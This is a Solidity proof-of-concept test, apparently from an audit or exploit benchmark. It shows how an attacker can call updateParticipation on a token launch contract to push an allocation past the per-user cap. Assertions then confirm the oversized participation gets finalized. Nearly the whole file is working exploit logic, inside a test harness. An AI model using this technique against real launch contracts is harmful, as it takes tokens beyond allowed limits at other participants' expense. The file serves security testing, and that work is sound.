// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;

import "./ExhibitHarness.sol";
import {Launch} from "../../src/Launch.sol";
import {
    CurrencyConfig,
    LaunchGroupSettings,
    LaunchGroupStatus,
    ParticipationInfo,
    ParticipationRequest,
    UpdateParticipationRequest
} from "../../src/Types.sol";

contract Exploit_39_L09_r1 is ExhibitHarness {
    bytes32 constant GROUP_ID = keccak256("exhibit.group.l09");
    bytes32 constant PART_ID_1 = keccak256("exhibit.part.1.l09");
    bytes32 constant PART_ID_2 = keccak256("exhibit.part.2.l09");
    bytes32 constant USER_ID = keccak256("exhibit.user.l09");

    function exploit() internal override {
        _impact("token_decimals", 18);

        address attacker = vm.addr(0xA11CE);
        _attacker(attacker);
        _protocol(address(launch));
        _measureToken(address(currency));

        _createGroup();
        _fundAttacker(attacker);
        bytes32 newId = _participateAndUpdate(attacker);

        LaunchGroupSettings memory settings = launch.getLaunchGroupSettings(GROUP_ID);
        ParticipationInfo memory info = launch.getParticipationInfo(newId);

        assertGt(info.tokenAmount, settings.maxTokenAmountPerUser, "oversized allocation not recorded");
        assertTrue(info.isFinalized, "oversized participation not finalized");
        assertEq(launch.getTokensSoldByLaunchGroup(GROUP_ID), info.tokenAmount, "tokens sold mismatch");
    }

    function _createGroup() private {
        uint256 dec = 10 ** launch.tokenDecimals();
        CurrencyConfig memory cfg = CurrencyConfig({tokenPriceBps: 5e17, isEnabled: true});
        LaunchGroupSettings memory settings = LaunchGroupSettings({
            finalizesAtParticipation: false,
            startsAt: block.timestamp,
            endsAt: block.timestamp + 1 days,
            maxTokenAllocation: 10000 * dec,
            minTokenAmountPerUser: 500 * dec,
            maxTokenAmountPerUser: 3000 * dec,
            status: LaunchGroupStatus.ACTIVE
        });

        vm.prank(manager);
        launch.createLaunchGroup(GROUP_ID, address(currency), cfg, settings);
    }

    function _fundAttacker(address attacker) private {
        uint256 dec = 10 ** launch.tokenDecimals();
        vm.prank(admin.addr);
        currency.transfer(attacker, 3000 * dec);
    }

    function _participateAndUpdate(address attacker) private returns (bytes32) {
        uint256 dec = 10 ** launch.tokenDecimals();

        ParticipationRequest memory req = ParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: GROUP_ID,
            launchParticipationId: PART_ID_1,
            userId: USER_ID,
            userAddress: attacker,
            tokenAmount: 1000 * dec,
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig1 = _signRequest(abi.encode(req));

        vm.startPrank(attacker);
        currency.approve(address(launch), type(uint256).max);
        launch.participate(req, sig1);
        vm.stopPrank();

        UpdateParticipationRequest memory ureq = UpdateParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: GROUP_ID,
            prevLaunchParticipationId: PART_ID_1,
            newLaunchParticipationId: PART_ID_2,
            userId: USER_ID,
            userAddress: attacker,
            tokenAmount: 5000 * dec,
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig2 = _signRequest(abi.encode(ureq));

        vm.prank(attacker);
        launch.updateParticipation(ureq, sig2);

        bytes32[] memory winners = new bytes32[](1);
        winners[0] = PART_ID_2;
        vm.prank(operator);
        launch.finalizeWinners(GROUP_ID, winners);

        return PART_ID_2;
    }
}
